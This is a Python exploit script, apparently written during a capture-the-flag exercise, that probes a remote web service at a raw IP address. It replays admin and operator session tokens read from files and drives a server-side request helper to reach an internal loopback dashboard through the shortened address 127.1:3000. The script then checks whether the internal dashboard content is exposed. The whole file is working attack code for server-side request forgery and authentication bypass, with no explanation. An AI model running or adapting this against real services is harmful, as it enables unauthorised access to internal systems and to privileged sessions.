import json,time,urllib.request,urllib.error,sys
sys.path.insert(0,'/home/thinh/ctf/bypassctf/scratch/72')
from probe_client import probe, token
B="http://20.207.193.56:8796"
ADMIN=open('/home/thinh/ctf/bypassctf/scratch/72/admin_token.txt').read().strip()
OP=token("operator")
def raw_get(path, cookie=None, noredirect=False):
    hdr={"Cookie":"ct_session="+cookie} if cookie else {}
    req=urllib.request.Request(B+path, headers=hdr)
    class NR(urllib.request.HTTPRedirectHandler):
        def redirect_request(self, *a, **k): return None
    op=urllib.request.build_opener(NR) if noredirect else urllib.request.build_opener()
    try:
        with op.open(req, timeout=12) as r: return r.status, dict(r.headers), r.read().decode(errors="replace")
    except urllib.error.HTTPError as e: return e.code, dict(e.headers), e.read().decode(errors="replace")
    except Exception as e: return -1, {}, str(e)
# 1. unauthenticated /dashboard behavior
st,h,b=raw_get("/dashboard", None, noredirect=True)
print("unauth /dashboard (no redirect follow):", st, h.get("Location"), len(b), b[:80].replace("\n"," "), flush=True); time.sleep(0.8)
# 2. probe to edge /dashboard, outer cookie admin
st, b = probe("http://127.1:3000/dashboard", ADMIN)
j=json.loads(b) if b.strip().startswith("{") else {}
body=j.get("body","")
print("probe->127.1:3000/dashboard outer=admin:", st, "inner", j.get("status"), "len", len(body), "has_dash", "Continuum - Dashboard" in body, "has_login", "Operations sign-in" in body, flush=True); time.sleep(0.8)
# 3. probe to edge /dashboard with operator outer cookie
st, b = probe("http://127.1:3000/dashboard", OP)
j=json.loads(b) if b.strip().startswith("{") else {}
body=j.get("body","")
print("probe->127.1:3000/dashboard outer=operator:", st, "inner", j.get("status"), "len", len(body), "has_dash", "Continuum - Dashboard" in body, "has_login", "Operations sign-in" in body, flush=True)
